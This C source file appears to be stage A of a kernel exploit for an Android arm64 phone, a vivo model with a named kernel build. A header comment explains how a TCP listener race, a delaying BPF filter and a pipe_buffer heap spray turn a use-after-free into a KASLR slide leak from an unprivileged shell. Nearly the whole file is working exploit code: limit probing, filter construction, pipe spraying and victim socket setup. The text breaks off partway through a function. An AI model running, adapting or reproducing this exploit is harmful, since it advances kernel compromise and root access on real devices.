/*
 * CVE-2026-143204 — Android/arm64 port, stage A: KASLR slide leak.
 *
 * Target: 6.12.58-android16-6-gdf8d34cadbf7-abogki584560711-4k
 * (vivo PD2618), shell uid 2000, SELinux Enforcing.
 *
 * Mechanics (public research by Hyunwoo Kim / @v4bel; own implementation):
 *   - an IPv6 TCP listener with TCP_DEFER_ACCEPT and a classic BPF filter
 *     delays one packet after its listener-state check;
 *   - the listener is morphed with connect(AF_UNSPEC) while a second
 *     connection (V/Q simultaneous open) queues out-of-order data;
 *   - when the delayed packet finally creates a request child, the child
 *     shallow-copies the parent's OOO RB tree, is discarded, and frees an
 *     sk_buff the parent still references;
 *   - an auxiliary TCP packet (B) is placed in that freed fclone slot and
 *     then freed through the stale tree; its data page goes back to the
 *     buddy allocator while the receive queue still references it;
 *   - kmalloc-2k pipe ring slabs (order-3, 8 pages) reuse the order-3 page
 *     fragment holding B; MSG_PEEK of B's 64 bytes exposes the third
 *     pipe_buffer's ops pointer (anon_pipe_buf_ops + KASLR slide).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/futex.h>
#include <linux/sock_diag.h>
#include <linux/tcp.h>
#include <netinet/in.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "profile.h"

#ifndef IPV6_2292PKTOPTIONS
#define IPV6_2292PKTOPTIONS 6
#endif
#ifndef IPV6_PKTINFO
#define IPV6_PKTINFO 50
#endif

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif
#ifndef IPV6_MINHOPCOUNT
#define IPV6_MINHOPCOUNT 73
#endif
#ifndef IPV6_V6ONLY
#define IPV6_V6ONLY 26
#endif
#ifndef TCP_DEFER_ACCEPT
#define TCP_DEFER_ACCEPT 9
#endif
#ifndef PR_GET_SECUREBITS
#define PR_GET_SECUREBITS 27
#endif

/* Active kernel profile: loaded at startup from the flat-JSON profile
 * (profiles/<device>-<build>-cve143204-profile.json), so no kernel
 * address, struct offset or KASLR window is compiled in.  Symbol values
 * are link-time VAs; runtime VA = link + slide. */
static struct cve143204_profile g_prof;

/* arm64 early KASLR (for reference, all numbers come from the profile):
 * range = (VMALLOC_END - KIMAGE_VADDR) / 2 with KIMAGE_VADDR =
 * 0xffffffc080000000, VMALLOC_END = 0xfffffffebf800000 => range =
 * 0x1f1fc00000; offset = range/2 + (range*seed >> 64) => 2 MiB aligned
 * inside [slide_min, slide_max). */

#define HOT_INSNS              4082U
#define PAY_OFFSETS_INSNS      3900U
#define HOT_X_DIVS             95U
#define HOT_MIN_INSNS          512U
#define LOST_LEN               96U
#define OOO_LEN                64U
#define PIPE_FILL_LEN          8193U
#define PIPE_DEFAULT_CAP       65536
#define PIPE_LEAK_COUNT        384U
#define PIPE_LEAK_SIZE         131072
#define PIPE_RETIRE_SIZE       16384
#define LEAK_LOST_SIZE         80U
#define CRED_B_LEN             96U
#define CRED_L_LEN             64U
#define LEAK_MAX_STAGES        8U
#define GLOBAL_RUNTIME_SEC     1800U
#define CONNECT_TIMEOUT_MS     500U
#define BARRIER_TIMEOUT_MS     2000U
#define RETRANSMIT_TIMEOUT_MS  5000U
#define RETAIN_TIMEOUT_MS      65000
#define BASE_PORT              20000U
#define PORT_GAP               4096U
#define MAX_ROUNDS             32U
#define MAX_FDS                48U

static const unsigned int leak_delay_us[LEAK_MAX_STAGES] = {
    8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U
};

static uint64_t g_deadline_ns;
static volatile sig_atomic_t g_interrupted;

/* ---------------------------------------------------------------- basic */

static inline uint64_t now_ns(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * UINT64_C(1000000000) + (uint64_t)ts.tv_nsec;
}

static inline uint64_t after_ms(unsigned int ms)
{
    return now_ns() + (uint64_t)ms * UINT64_C(1000000);
}

static inline bool stopping(void)
{
    return g_interrupted != 0 || now_ns() >= g_deadline_ns;
}

static inline void relax_cpu(void)
{
    __asm__ __volatile__("yield" ::: "memory");
}

static void on_signal(int sig)
{
    (void)sig;
    g_interrupted = 1;
}

static void install_signals(void)
{
    struct sigaction sa;

    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = on_signal;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);
    sigaction(SIGALRM, &sa, NULL);
}

static int pin_cpu(int cpu)
{
    cpu_set_t set;

    if (cpu < 0)
        return EINVAL;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set) == 0 ? 0 : errno;
}

static void futex_wait_word(atomic_int *word, int expected)
{
    syscall(SYS_futex, (int *)word, FUTEX_WAIT_PRIVATE, expected, NULL, NULL,
            0);
}

static void futex_wake_word(atomic_int *word)
{
    syscall(SYS_futex, (int *)word, FUTEX_WAKE_PRIVATE, INT_MAX, NULL, NULL,
            0);
}

static bool wait_word(atomic_int *word, uint64_t deadline)
{
    while (atomic_load_explicit(word, memory_order_acquire) == 0) {
        if (stopping() || now_ns() >= deadline)
            return false;
        relax_cpu();
    }
    return true;
}

static void busy_wait_us(unsigned int us)
{
    uint64_t end = now_ns() + (uint64_t)us * UINT64_C(1000);

    if (end > g_deadline_ns)
        end = g_deadline_ns;
    while (!g_interrupted && now_ns() < end)
        relax_cpu();
}

static int set_int_opt(int fd, int level, int optname, int value)
{
    if (setsockopt(fd, level, optname, &value, sizeof(value)) != 0)
        return errno;
    return 0;
}

static struct sock_filter insn(uint16_t code, uint8_t jt, uint8_t jf,
                               uint32_t k)
{
    struct sock_filter f = { code, jt, jf, k };

    return f;
}

/* ---------------------------------------------------------- socket utils */

/* 实际采用的 hot filter 指令数：开跑自检探出来的（pick_hot_insns），0 = 还没探。 */
static unsigned int g_hot_insns;

static int attach_filter_n(int fd, const struct sock_filter *prog,
                           unsigned int len)
{
    struct sock_fprog fp = {
        .len = (unsigned short)len,
        .filter = (struct sock_filter *)(uintptr_t)prog,
    };

    return setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &fp, sizeof(fp)) == 0
               ? 0
               : errno;
}

static int attach_filter(int fd, const struct sock_filter *prog)
{
    return attach_filter_n(fd, prog,
                           g_hot_insns != 0U ? g_hot_insns : BPF_MAXINSNS);
}

static int detach_filter(int fd)
{
    int zero = 0;

    return setsockopt(fd, SOL_SOCKET, SO_DETACH_FILTER, &zero,
                      sizeof(zero)) == 0
               ? 0
               : errno;
}

/*
 * 9.684（ExtractKit）: 建连与挂过滤器的每一步都记下名字。失败时只打 strerror
 * 分不清是「socket 建不出来」还是「4096 指令的 classic BPF 挂不上」，而本机
 * （6.6.118）Stage A 384 组全部 ENOMEM。开跑前先做一次自检，把这两条分开。
 */
static const char *g_step = "?";
static unsigned int g_aux_fail;
static int g_last_aux_err;
#define AUX_FAIL_LIMIT 16U

static long read_long_file(const char *path)
{
    char buf[64];
    FILE *f = fopen(path, "r");
    long v;

    if (f == NULL)
        return -1;
    if (fgets(buf, sizeof(buf), f) == NULL) {
        fclose(f);
        return -1;
    }
    fclose(f);
    v = strtol(buf, NULL, 10);
    return v;
}

static long rlim_cur(int res)
{
    struct rlimit rl;

    return getrlimit(res, &rl) == 0 ? (long)rl.rlim_cur : -1;
}

static long rlim_max(int res)
{
    struct rlimit rl;

    return getrlimit(res, &rl) == 0 ? (long)rl.rlim_max : -1;
}

static void probe_cgroup(void)
{
    char buf[256], *path = NULL;
    FILE *f = fopen("/proc/self/cgroup", "r");

    if (f == NULL) {
        printf("[*] cgroup: unreadable\n");
        return;
    }
    while (fgets(buf, sizeof(buf), f) != NULL) {
        char *nl = strchr(buf, '\n');
        char *sep = strstr(buf, "::");

        if (nl != NULL)
            *nl = 0;
        printf("[*] cgroup: %s\n", buf);
        if (path == NULL && sep != NULL)
            path = strdup(sep + 2);
    }
    fclose(f);
    if (path != NULL) {
        char p[512];

        snprintf(p, sizeof(p), "/sys/fs/cgroup%s/memory.current", path);
        printf("[*] mem current=%ld", read_long_file(p));
        snprintf(p, sizeof(p), "/sys/fs/cgroup%s/memory.max", path);
        printf(" max=%ld\n", read_long_file(p));
        free(path);
    }
    /* Android 的 memcg 在 cgroup v1 的 /dev/memcg 上，v2 里看不到 memory 控制器。 */
    {
        char p[512];

        snprintf(p, sizeof(p),
                 "/dev/memcg/apps/uid_%d/pid_%d/memory.usage_in_bytes",
                 (int)getuid(), (int)getpid());
        printf("[*] memcg apps usage=%ld", read_long_file(p));
        snprintf(p, sizeof(p),
                 "/dev/memcg/apps/uid_%d/pid_%d/memory.limit_in_bytes",
                 (int)getuid(), (int)getpid());
        printf(" limit=%ld", read_long_file(p));
        printf(" system_usage=%ld\n",
               read_long_file("/dev/memcg/system/memory.usage_in_bytes"));
    }
}


static unsigned int g_filter_cap;

static void probe_env(void)
{
    static struct sock_filter ret1[1] = { { BPF_RET | BPF_K, 0, 0, 0xffffffffU } };
    long before, hard, after;
    struct rlimit rl;
    int fd, e_af = 0, e_ret1 = 0;

    /* BPF 程序按页计入 memcg / memlock。9.684 真机读数：memlock 软上限 64 KiB、
     * 「2K 条能挂、4K 条 ENOMEM」。开跑前先把软上限抬到硬上限，再看还能挂多长。 */
    before = rlim_cur(RLIMIT_MEMLOCK);
    hard = rlim_max(RLIMIT_MEMLOCK);
    if (getrlimit(RLIMIT_MEMLOCK, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        (void)setrlimit(RLIMIT_MEMLOCK, &rl);
    }
    after = rlim_cur(RLIMIT_MEMLOCK);
    printf("[*] memlock before=%ld max=%ld after=%ld\n", before, hard, after);

    fd = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0) {
        e_af = errno;
    } else {
        e_ret1 = attach_filter_n(fd, ret1, 1);
        close(fd);
    }
    /* 9.686（ExtractKit）：单 socket 能挂多长的 classic BPF，闸不是 RLIMIT_MEMLOCK
     * 而是 net.core.optmem_max —— 6.6 的 __sk_attach_prog 算 fsize = len*8 + 80，
     * 与 sysctl_optmem_max 比较后返回 ENOMEM（本机 20480 ⇒ 上限 2550 条）。
     * 9.685 的阶梯探测每个失败档都会先向 memlock 计入再经 RCU 释放，把后续探测
     * 全污染，真机上因此只挑到 512 条。这里只按 optmem 算上限，探测统一交给
     * pick_hot_insns()（成对挂载，见下）。 */
    {
        long optmem = read_long_file("/proc/sys/net/core/optmem_max");
        long cap = BPF_MAXINSNS;

        /* __sk_attach_prog 的两道检查都拿 len*8+80 与 optmem_max 比，第二道是
         * sk_omem_alloc + fsize >= optmem_max（b.hs），全新 socket 上
         * sk_omem_alloc 为 0，所以 8n+80 必须严格小于上限（2549 而非 2550）。 */
        if (optmem > 88) {
            cap = (optmem - 80) / 8 - 1;
            if (cap > (long)BPF_MAXINSNS)
                cap = BPF_MAXINSNS;
            if (cap < (long)HOT_MIN_INSNS)
                cap = HOT_MIN_INSNS;
        }
        g_filter_cap = (unsigned int)cap;
        printf("[*] probe af_inet=%d filter1=%d filter_cap=%u optmem=%ld"
               " memlock=%ld\n",
               e_af, e_ret1, g_filter_cap, optmem, rlim_cur(RLIMIT_MEMLOCK));
    }
    printf("[*] limits nofile=%ld as=%ld memlock=%ld nproc=%ld optmem=%ld"
           " rmem_max=%ld somaxconn=%ld jit_limit=%ld\n",
           rlim_cur(RLIMIT_NOFILE), rlim_cur(RLIMIT_AS),
           rlim_cur(RLIMIT_MEMLOCK), rlim_cur(RLIMIT_NPROC),
           read_long_file("/proc/sys/net/core/optmem_max"),
           read_long_file("/proc/sys/net/core/rmem_max"),
           read_long_file("/proc/sys/net/core/somaxconn"),
           read_long_file("/proc/sys/net/core/bpf_jit_limit"));
    probe_cgroup();
}

static int send_exact_once(int fd, const void *data, size_t len)
{
    ssize_t n;

    do {
        n = send(fd, data, len, MSG_DONTWAIT | MSG_NOSIGNAL);
    } while (n < 0 && errno == EINTR && !stopping());
    return n == (ssize_t)len ? 0 : (n < 0 ? errno : EIO);
}

static int connect_wait(int fd, const struct sockaddr *addr, socklen_t alen,
                        uint64_t deadline)
{
    unsigned int quick = 0;

    for (;;) {
        int rc = connect(fd, addr, alen);

        if (rc == 0 || (rc < 0 && errno == EISCONN))
            return 0;
        if (rc < 0 && errno != EINPROGRESS && errno != EALREADY &&
            errno != EINTR)
            return errno;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        if (++quick >= 128U)
            break;
        relax_cpu();
    }
    for (;;) {
        struct pollfd pfd = { .fd = fd, .events = POLLOUT };
        uint64_t now = now_ns();
        int timeout, rc, soerr = 0;
        socklen_t slen = sizeof(soerr);

        if (g_interrupted || now >= deadline)
            return ETIMEDOUT;
        timeout = (int)((deadline - now + 999999) / 1000000);
        if (timeout < 1)
            timeout = 1;
        rc = poll(&pfd, 1, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            return errno;
        }
        if (rc == 0)
            return ETIMEDOUT;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &slen) != 0)
            return errno;
        return soerr;
    }
}

static int accept_wait(int listener, uint64_t deadline)
{
    unsigned int quick = 0;

    for (;;) {
        int fd = accept4(listener, NULL, NULL, SOCK_NONBLOCK | SOCK_CLOEXEC);

        if (fd >= 0)
            return fd;
        if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
            return -errno;
        if (g_interrupted || now_ns() >= deadline)
            return -ETIMEDOUT;
        if (++quick >= 128U)
            break;
        relax_cpu();
    }
    for (;;) {
        struct pollfd pfd = { .fd = listener, .events = POLLIN };
        uint64_t now = now_ns();
        int timeout, rc, fd;

        if (g_interrupted || now >= deadline)
            return -ETIMEDOUT;
        timeout = (int)((deadline - now + 999999) / 1000000);
        if (timeout < 1)
            timeout = 1;
        rc = poll(&pfd, 1, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            return -errno;
        }
        if (rc == 0)
            return -ETIMEDOUT;
        fd = accept4(listener, NULL, NULL, SOCK_NONBLOCK | SOCK_CLOEXEC);
        if (fd >= 0)
            return fd;
        if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
            return -errno;
    }
}

/* IPv4 listener for auxiliary pairs */
static int make_v4_listener(struct sockaddr_in *out)
{
    struct sockaddr_in addr;
    socklen_t len = sizeof(addr);
    int fd, one = 1;

    g_step = "v4.socket";
    fd = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    g_step = "v4.reuseaddr";
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0)
        goto fail;
    g_step = "v4.nodelay";
    if (setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    g_step = "v4.bind";
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0)
        goto fail;
    g_step = "v4.listen";
    if (listen(fd, 64) != 0)
        goto fail;
    g_step = "v4.getsockname";
    if (getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

struct tcp_pair {
    int tx;
    int rx;
};

/* Connected IPv4 pair, filter attached to the receive side */
static int make_aux_pair(const struct sock_filter *filter, struct tcp_pair *p)
{
    struct sockaddr_in addr;
    int listener, accepted, err;

    p->tx = -1;
    p->rx = -1;
    listener = make_v4_listener(&addr);
    if (listener < 0)
        return -listener;
    g_step = "aux.tx.socket";
    p->tx = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (p->tx < 0) {
        err = errno;
        goto fail;
    }
    g_step = "aux.tx.nodelay";
    err = set_int_opt(p->tx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        goto fail;
    g_step = "aux.tx.connect";
    err = connect_wait(p->tx, (struct sockaddr *)&addr, sizeof(addr),
                       after_ms(CONNECT_TIMEOUT_MS));
    if (err)
        goto fail;
    g_step = "aux.tx.accept";
    accepted = accept_wait(listener, after_ms(CONNECT_TIMEOUT_MS));
    if (accepted < 0) {
        err = -accepted;
        goto fail;
    }
    p->rx = accepted;
    g_step = "aux.rx.nodelay";
    err = set_int_opt(p->rx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        goto fail;
    g_step = "aux.rx.filter";
    err = attach_filter(p->rx, filter);
    if (err)
        goto fail;
    close(listener);
    return 0;

fail:
    if (p->rx >= 0)
        close(p->rx);
    if (p->tx >= 0)
        close(p->tx);
    close(listener);
    p->rx = -1;
    p->tx = -1;
    return err;
}

static int read_ooo_packets(int fd, unsigned int *packets)
{
    struct tcp_info info;
    socklen_t len = sizeof(info);

    memset(&info, 0, sizeof(info));
    if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len) != 0)
        return errno;
    *packets = info.tcpi_rcv_ooopack;
    return 0;
}

static int read_sock_mem(int fd, unsigned int *rmem, unsigned int *backlog)
{
    uint32_t info[SK_MEMINFO_VARS];
    socklen_t len = sizeof(info);

    memset(info, 0, sizeof(info));
    if (getsockopt(fd, SOL_SOCKET, SO_MEMINFO, info, &len) != 0)
        return errno;
    if (len < (SK_MEMINFO_BACKLOG + 1U) * sizeof(info[0]))
        return EPROTO;
    *rmem = info[SK_MEMINFO_RMEM_ALLOC];
    *backlog = info[SK_MEMINFO_BACKLOG];
    return 0;
}

static int wait_queued(int fd, int need, uint64_t deadline)
{
    for (;;) {
        int queued = 0;

        if (ioctl(fd, FIONREAD, &queued) != 0)
            return errno;
        if (queued >= need)
            return 0;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        usleep(1000);
    }
}

static int consume_exact(int fd, size_t len)
{
    unsigned char buf[LOST_LEN];
    size_t done = 0;

    if (len > sizeof(buf))
        return EINVAL;
    while (done < len) {
        ssize_t n = recv(fd, buf + done, len - done, MSG_DONTWAIT);

        if (n > 0) {
            done += (size_t)n;
            continue;
        }
        if (n < 0 && errno == EINTR)
            continue;
        return n < 0 ? errno : ECONNRESET;
    }
    return 0;
}

static int wait_all_acked(int fd, uint64_t deadline, unsigned int *last)
{
    for (;;) {
        struct tcp_info info;
        socklen_t len = sizeof(info);

        memset(&info, 0, sizeof(info));
        if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len) != 0)
            return errno;
        *last = info.tcpi_unacked;
        if (info.tcpi_unacked == 0)
            return 0;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        usleep(1000);
    }
}

static unsigned int budget_pipes(void)
{
    struct rlimit rl;
    uint64_t fds;

    if (getrlimit(RLIMIT_NOFILE, &rl) != 0)
        return 0;
    if (rl.rlim_cur < rl.rlim_max) {
        rl.rlim_cur = rl.rlim_max;
        if (setrlimit(RLIMIT_NOFILE, &rl) != 0)
            return 0;
    }
    fds = rl.rlim_cur == RLIM_INFINITY ? UINT64_C(1000000) : rl.rlim_cur;
    if (fds <= MAX_FDS)
        return 0;
    fds = (fds - MAX_FDS) / 2U;
    if (fds > 768U)
        fds = 768U;
    return (unsigned int)fds;
}

static unsigned int create_pipes(int (*pipes)[2], unsigned int want)
{
    unsigned int made = 0;

    while (made < want && !stopping()) {
        if (pipe2(pipes[made], O_CLOEXEC) != 0)
            break;
        made++;
    }
    return made;
}

static unsigned int fill_pipes(int (*pipes)[2], unsigned int made)
{
    static unsigned char buf[PIPE_FILL_LEN];
    unsigned int i, filled = 0;

    memset(buf, 'Q', sizeof(buf));
    for (i = 0; i < made && !stopping(); i++) {
        size_t off = 0;

        while (off < sizeof(buf)) {
            ssize_t n = write(pipes[i][1], buf + off, sizeof(buf) - off);

            if (n > 0) {
                off += (size_t)n;
                continue;
            }
            if (n < 0 && errno == EINTR && !stopping())
                continue;
            break;
        }
        if (off != sizeof(buf))
            break;
        filled++;
    }
    return filled;
}

static void retire_pipes(int (*pipes)[2], unsigned int made)
{
    unsigned int i;

    for (i = 0; i < made; i++) {
        if (pipes[i][1] >= 0) {
            do {
                errno = 0;
            } while (fcntl(pipes[i][1], F_SETPIPE_SZ, PIPE_RETIRE_SIZE) <
                         0 && errno == EINTR);
        }
    }
}

static void close_pipes(int (*pipes)[2], unsigned int made)
{
    unsigned int i;

    for (i = 0; i < made; i++) {
        if (pipes[i][0] >= 0) {
            close(pipes[i][0]);
            pipes[i][0] = -1;
        }
        if (pipes[i][1] >= 0) {
            close(pipes[i][1]);
            pipes[i][1] = -1;
        }
    }
}

/* ------------------------------------------------------------ hot filter */

static struct sock_filter *build_hot_filter(unsigned int x_divs,
                                            unsigned int total)
{
    struct sock_filter *p;
    size_t i = 0, jump_over_hot, classifier;
    unsigned int hot, fixed, pay, rest, k;

    if (total < HOT_MIN_INSNS || total > BPF_MAXINSNS)
        return NULL;
    p = calloc(total, sizeof(*p));
    if (!p)
        return NULL;
    /* X = TCP payload offset (data offset field >> 4 << 2) */
    p[i++] = insn(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
    p[i++] = insn(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
    p[i++] = insn(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
    p[i++] = insn(BPF_MISC | BPF_TAX, 0, 0, 0);
    p[i++] = insn(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
    p[i++] = insn(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
    p[i++] = insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
    p[i++] = insn(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    p[i++] = insn(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, (uint32_t)'P');
    jump_over_hot = i++;
    /* 热区 = 总长 - 9 条头部 - 2 条尾部（LSH/RET）- 4 条分类器。
     * 4K 时 pay=3900 / div=95 / mod=84，与上游常量逐条一致；更短时按比例缩。 */
    hot = total - 15U;
    fixed = 1U + (x_divs != 0U ? 1U + x_divs : 0U);
    rest = (unsigned int)(((unsigned long long)hot * 84ULL) / 4081ULL);
    if (rest < 1U)
        rest = 1U;
    if (hot <= fixed + rest) {
        free(p);
        return NULL;
    }
    pay = hot - fixed - rest;
    for (k = 0; k < pay; k++)
        p[i++] = insn(BPF_LD | BPF_W | BPF_ABS, 0, 0,
                      SKF_AD_OFF + SKF_AD_PAY_OFFSET);
    p[i++] = insn(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    if (x_divs != 0U) {
        p[i++] = insn(BPF_LDX | BPF_IMM, 0, 0, 1);
        for (k = 0; k < x_divs; k++)
            p[i++] = insn(BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
    }
    for (k = 0; k < rest; k++)
        p[i++] = insn(BPF_ALU | BPF_MOD | BPF_K, 0, 0, UINT32_MAX);
    p[i++] = insn(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 16);
    p[i++] = insn(BPF_RET | BPF_A, 0, 0, 0);

    classifier = i;
    if (classifier <= jump_over_hot + 1U ||
        classifier - jump_over_hot - 1U > UINT32_MAX) {
        free(p);
        return NULL;
    }
    p[jump_over_hot] =
        insn(BPF_JMP | BPF_JA, 0, 0,
             (uint32_t)(classifier - jump_over_hot - 1U));
    /* payload[0] == 'L' -> drop (0); everything else passes */
    p[i++] = insn(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, (uint32_t)'L');
    p[i++] = insn(BPF_RET | BPF_K, 0, 0, 0);
    p[i++] = insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
    if (i != total) {
        free(p);
        return NULL;
    }
    return p;
}

/* 一次探测：把同一个 prog 挂到两个 socket 上。Stage A 每轮要挂 victim listener
 * 与辅助 rx 各一次（uar.c 的 make_aux_pair / make_victim），两个内核 prog 共享
 * 同一份 RLIMIT_MEMLOCK（本机软硬都是 64 KiB），只探一个 socket 会高估能力。 */
static int probe_pair(struct sock_filter *prog, unsigned int n)
{
    int fd[2] = { -1, -1 };
    int err = 0, i;

    for (i = 0; i < 2 && err == 0; i++) {
        fd[i] = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
        if (fd[i] < 0)
            err = errno;
        else
            err = attach_filter_n(fd[i], prog, n);
    }
    for (i = 0; i < 2; i++)
        if (fd[i] >= 0)
            close(fd[i]);
    return err;
}

/* 用真实指令形态探测「本机还能挂多长的 hot filter」：合成的 ADD 序列与真实的
 * 包读取 + 取模序列在 JIT 后大小不同，只有用真过滤器试才作数。
 * 环境变量 UAR_FILTER_INSNS 强制长度、UAR_FILTER_SLEEP_MS 调整冷却（调试用）。 */
static unsigned int pick_hot_insns(unsigned int x_divs)
{
    const char *env = getenv("UAR_FILTER_INSNS");
    const char *env_ms = getenv("UAR_FILTER_SLEEP_MS");
    static const unsigned int frac_num[5] = { 1, 3, 1, 1, 1 };
    static const unsigned int frac_den[5] = { 1, 4, 2, 3, 4 };
    unsigned int cand[8];
    unsigned int ncand = 0, want = 0, i, k;
    unsigned int cap = g_filter_cap != 0U ? g_filter_cap : BPF_MAXINSNS;
    unsigned int sleep_ms = 1500;

    if (env != NULL) {
        long v = strtol(env, NULL, 10);

        if (v >= (long)HOT_MIN_INSNS && v <= (long)BPF_MAXINSNS)
            want = (unsigned int)v;
    }
    if (env_ms != NULL) {
        long v = strtol(env_ms, NULL, 10);

        if (v >= 50 && v <= 10000)
            sleep_ms = (unsigned int)v;
    }
    /* 候选从 optmem 上限往下取：上限档本身几乎必然 ENOMEM（8n+80 贴着
     * optmem_max），但它能立刻告诉我们「这台机最多就这么长」。 */
    for (i = 0; i < 5U; i++) {
        unsigned int n = (unsigned int)(((unsigned long long)cap *
                                        frac_num[i]) /
                                       frac_den[i]);
        unsigned int j;
        bool dup = false;

        if (n > BPF_MAXINSNS)
            n = BPF_MAXINSNS;
        if (n < HOT_MIN_INSNS)
            n = HOT_MIN_INSNS;
        for (j = 0; j < ncand; j++)
            if (cand[j] == n)
                dup = true;
        if (!dup)
            cand[ncand++] = n;
    }
    /* 程序按页计入 memlock、释放走 RCU：先让前面的额度落下去再挑。 */
    usleep(300000);
    for (i = 0; i < ncand; i++) {
        unsigned int n = want != 0U ? want : cand[i];
        struct sock_filter *prog;
        int attempt, err = 0;

        prog = build_hot_filter(x_divs, n);
        if (prog == NULL) {
            printf("[!] build_hot_filter rejected insns=%u\n", n);
            fflush(stdout);
            continue;
        }
        /* 同一长度试两次：第一次失败若只是上一个 prog 还没被 RCU 放掉，
         * 冷却后第二次会成功；两次都失败才说明这个长度真的挂不上。 */
        for (attempt = 0; attempt < 2; attempt++) {
            err = probe_pair(prog, n);
            printf("[*] hot filter try insns=%u err=%d pair=1 attempt=%d\n", n,
                   err, attempt + 1);
            fflush(stdout);
            if (err == 0)
                break;
            if (attempt == 0)
                usleep((useconds_t)sleep_ms * 1000U);
        }
        free(prog);
        if (err == 0) {
            /* 探测用的两个 prog 也要 RCU 回收，否则第一轮真挂载就 ENOMEM。 */
            usleep((useconds_t)sleep_ms * 1000U);
            return n;
        }
        if (want != 0U)
            break;
        usleep((useconds_t)sleep_ms * 1000U);
    }
    printf("[!] no attachable hot filter length (cap=%u memlock=%ld)\n", cap,
           rlim_cur(RLIMIT_MEMLOCK));
    fflush(stdout);
    return 0;
}

/* -------------------------------------------------------------- the race */

struct old_arg {
    uint16_t port;
    int cpu;
    int fd;
    atomic_int ready, go, cancel, armed, done;
    atomic_int error;
};

struct lane {
    int fd;
    int cpu;
    bool sender;
    struct sockaddr_in6 dest;
    struct old_arg *old;
    atomic_int ready, go, cancel, done;
    uint64_t start_ns, deadline_ns;
    int final_error;
    int first_connect_errno;
    bool l_done, v_done, l_before_v;
    bool peer_inflight_sampled, peer_inflight_at_v;
};

struct held_round {
    int victim_fd, q_fd, old_fd;
};

struct race_result {
    int victim_fd, q_fd, old_fd;
    bool hazardous;
    unsigned int attempt;
    unsigned int victim_ooo;
    struct held_round held[MAX_ROUNDS];
    unsigned int held_count;
};

struct race_cfg {
    unsigned int attempts;
    unsigned int delay_us;
    uint64_t lead_ns, q_lag_ns, v_lag_ns;
    uint16_t port_offset;
};

static int make_victim(const struct sock_filter *filter, uint16_t port,
                       struct sockaddr_in6 *out)
{
    struct sockaddr_in6 addr;
    socklen_t len = sizeof(addr);
    int fd, one = 1, zero = 0, tmo = RETAIN_TIMEOUT_MS;

    fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) !=
            0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &tmo, sizeof(tmo)) !=
            0)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin6_family = AF_INET6;
